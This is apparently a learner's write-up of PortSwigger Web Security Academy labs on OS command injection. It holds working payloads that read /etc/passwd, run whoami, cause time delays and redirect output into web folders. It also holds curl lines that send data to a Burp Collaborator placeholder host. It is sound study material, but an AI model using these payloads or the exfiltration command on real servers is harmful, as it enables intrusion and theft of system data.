# OS Command Injection — PortSwigger Web Security Academy

![OS command injection](images/overview/command-injection.png)

﷽

## Concept

OS command injection is a vulnerability that occurs when an application places user input directly into a system shell command. Because the input becomes part of the command, an attacker can run additional commands on the server — for example, reading files, learning the current user, or delaying the response to confirm execution when no output is returned.

- **Visible (output returned):** a separator such as `|` runs a second command and its output appears in the response (e.g. `|cat /etc/passwd`, `|whoami`).
- **Blind — time delays:** no output is returned, so `sleep 10` after `||` proves execution through response time.
- **Blind — output redirection:** command output is written with `>` into a web-accessible folder, then read back through the normal file endpoint.
- **Blind — out-of-band:** the command sends data to an attacker-controlled server (Burp Collaborator) because nothing else is visible — labs 0.4–0.5.
- **Prevention:** do not pass user input to shell commands; use APIs that do not invoke a shell, validate input strictly, and run the application with least privilege.

---

<details>
<summary>1. OS command injection, simple case</summary>

**What I did:**

1. Navigate to product page, click "Check stock".
2. Intercept in Burp: `POST /product/stock` with `productId=2&storeId=1`.
3. Test injection: `storeId=1|` → syntax error confirms shell execution.
4. Inject `storeId=1|cat /etc/passwd` → returns user list.
5. For solution: `storeId=1|whoami` → returns `academy`.
6. Submit `academy` to complete the lab.

**Why it worked:** `productId`/`storeId` are interpolated into a shell command and the raw output is returned, so `|` chains a second command whose output becomes the response.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `storeId=1|` | Syntax error (shell confirmed) |
| 2 | `storeId=1|cat /etc/passwd` | User list returned |
| 3 | `storeId=1|whoami` | `academy` |

**Screenshots:**

![Product page — stock check](images/01-os-command-injection-simple-case/01-product-page-stock-check.png)

![Burp Suite — normal stock check request/response](images/01-os-command-injection-simple-case/02-burp-stock-request-response.png)

![Burp Suite — test pipe character syntax error](images/01-os-command-injection-simple-case/03-test-pipe-character-syntax-error.png)

![Burp Suite — command injection reading /etc/passwd](images/01-os-command-injection-simple-case/04-command-injection-etc-passwd.png)

![Lab solved — whoami returns academy](images/01-os-command-injection-simple-case/05-solved.png)

![Product page overview](images/01-os-command-injection-simple-case/06-product-page-overview.png)

</details>

---

<details>
<summary>2. Blind OS command injection with time delays</summary>

**What I did:**

1. Open feedback page, fill form, submit normally.
2. Intercept in Burp: `POST /feedback/submit` with `email=iMoon07@portswigger.com`.
3. Test injection: `email=iMoon07@portswigger.com||sleep 10||` — response takes ~10 seconds.
4. Confirm with spaced payload: `email=iMoon07@portswigger.com|| sleep 10 ||` — same 10s delay.
5. Lab solved.

**Why it worked:** the output is not returned (blind), but `sleep 10` makes execution observable through response time — Burp showed `10.195 millis`.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `email=...||sleep 10||` | ~10s response delay |
| 2 | `email=...|| sleep 10 ||` | ~10s response delay |

**Screenshots:**

![Feedback page](images/02-blind-time-delays/01-feedback-page.png)

![Burp Suite — normal feedback submit](images/02-blind-time-delays/02-burp-normal-feedback-submit.png)

![Burp Suite — test injection with sleep 10](images/02-blind-time-delays/03-test-injection-sleep-10.png)

![Burp Suite — test injection with spaced sleep 10](images/02-blind-time-delays/04-test-injection-sleep-10-spaced.png)

![Burp Suite — response showing 10 sec delay](images/02-blind-time-delays/05-response-10-sec-delay.png)

![Lab solved](images/02-blind-time-delays/06-solved.png)

</details>

---

<details>
<summary>3. Blind OS command injection with output redirection</summary>

**What I did:**

1. Open feedback page, submit normally — intercept in Burp: `POST /feedback/submit`.
2. Confirm blind RCE with time delay: `email=test@test.com||sleep 10||` — 10.232s delay.
3. Find writable path: use Repeater to GET `/image?filename=21.jpg` — confirms `/var/www/images/` accessible.
4. Inject whoami output redirection: `email=test@portswigger.com||whoami>/var/www/images/imoon07.txt||`.
5. Retrieve output: `GET /image?filename=imoon07.txt` → returns `peter-rSjPiz`.
6. Inject cat /etc/passwd redirection: `email=test@portswigger.com||cat /etc/passwd>/var/www/images/imoon07.txt||`.
7. Retrieve: `GET /image?filename=imoon07.txt` → full `/etc/passwd` output.
8. Submit `peter-rSjPiz` as answer to complete lab.

**Why it worked:** blind output was not lost — `>` wrote it into the web-served `/var/www/images/` folder, turning a blind channel into a readable one through the existing image endpoint.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | `email=...||sleep 10||` | 10.232s delay |
| 2 | `email=...||whoami>/var/www/images/imoon07.txt||` | File written |
| 3 | `GET /image?filename=imoon07.txt` | `peter-rSjPiz` |
| 4 | `email=...||cat /etc/passwd>/var/www/images/imoon07.txt||` | File written |
| 5 | `GET /image?filename=imoon07.txt` | Full `/etc/passwd` |

**Screenshots:**

![Feedback page](images/03-blind-output-redirection/01-feedback-page.png)

![Burp Suite — normal feedback submit](images/03-blind-output-redirection/02-burp-normal-feedback-submit.png)

![Burp Suite — test injection with sleep 10](images/03-blind-output-redirection/03-test-injection-sleep-10.png)

![Burp Suite — test injection sleep 10 v2](images/03-blind-output-redirection/04-test-injection-sleep-10-v2.png)

![Burp Suite — response 10 sec delay](images/03-blind-output-redirection/05-response-10-sec-delay.png)

![Burp Suite — GET existing image 21.jpg to find path](images/03-blind-output-redirection/06-injection-whoami-redirect.png)

![Burp Suite — inject whoami redirect to imoon07.txt](images/03-blind-output-redirection/07-get-redirected-output-whoami.png)

![Browser — GET imoon07.txt returns whoami output](images/03-blind-output-redirection/08-injection-cat-etc-passwd-redirect.png)

![Burp Suite — inject cat /etc/passwd redirect to imoon07.txt](images/03-blind-output-redirection/09-get-redirected-etc-passwd.png)

![Browser — GET imoon07.txt returns full passwd](images/03-blind-output-redirection/10-solved.png)

![Burp Suite — whoami request detail](images/03-blind-output-redirection/11-burp-whoami-request.png)

![Burp Suite — cat /etc/passwd request detail](images/03-blind-output-redirection/12-burp-cat-etc-passwd-request.png)

![Lab solved confirmation](images/03-blind-output-redirection/13-solved-confirmation.png)

</details>

---

<details>
<summary>4. Blind OS command injection with out-of-band interaction</summary>

**What I did:**

Status: Todo — requires Burp Collaborator (Burp Suite Professional).

**Why it worked:** no visible difference at all; the command sends data to an attacker-controlled server (Burp Collaborator).

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | Command + `curl http://BURP_COLLABORATOR_SUBDOMAIN.burpcollaborator.net/` | Collaborator interaction received |

**Screenshots:**

None yet — screenshots go in `images/04-blind-out-of-band-interaction/`.

</details>

---

<details>
<summary>5. Blind OS command injection with out-of-band data exfiltration</summary>

**What I did:**

Status: Todo — requires Burp Collaborator (Burp Suite Professional).

**Why it worked:** the command exfiltrates data via DNS/HTTP to Burp Collaborator because nothing else is visible.

**Payloads:**

| Step | Input | Output |
|------|-------|--------|
| 1 | Command + `curl http://$(whoami).BURP_COLLABORATOR_SUBDOMAIN.burpcollaborator.net/` | DNS exfiltration |

**Screenshots:**

None yet — screenshots go in `images/05-blind-out-of-band-data-exfiltration/`.

</details>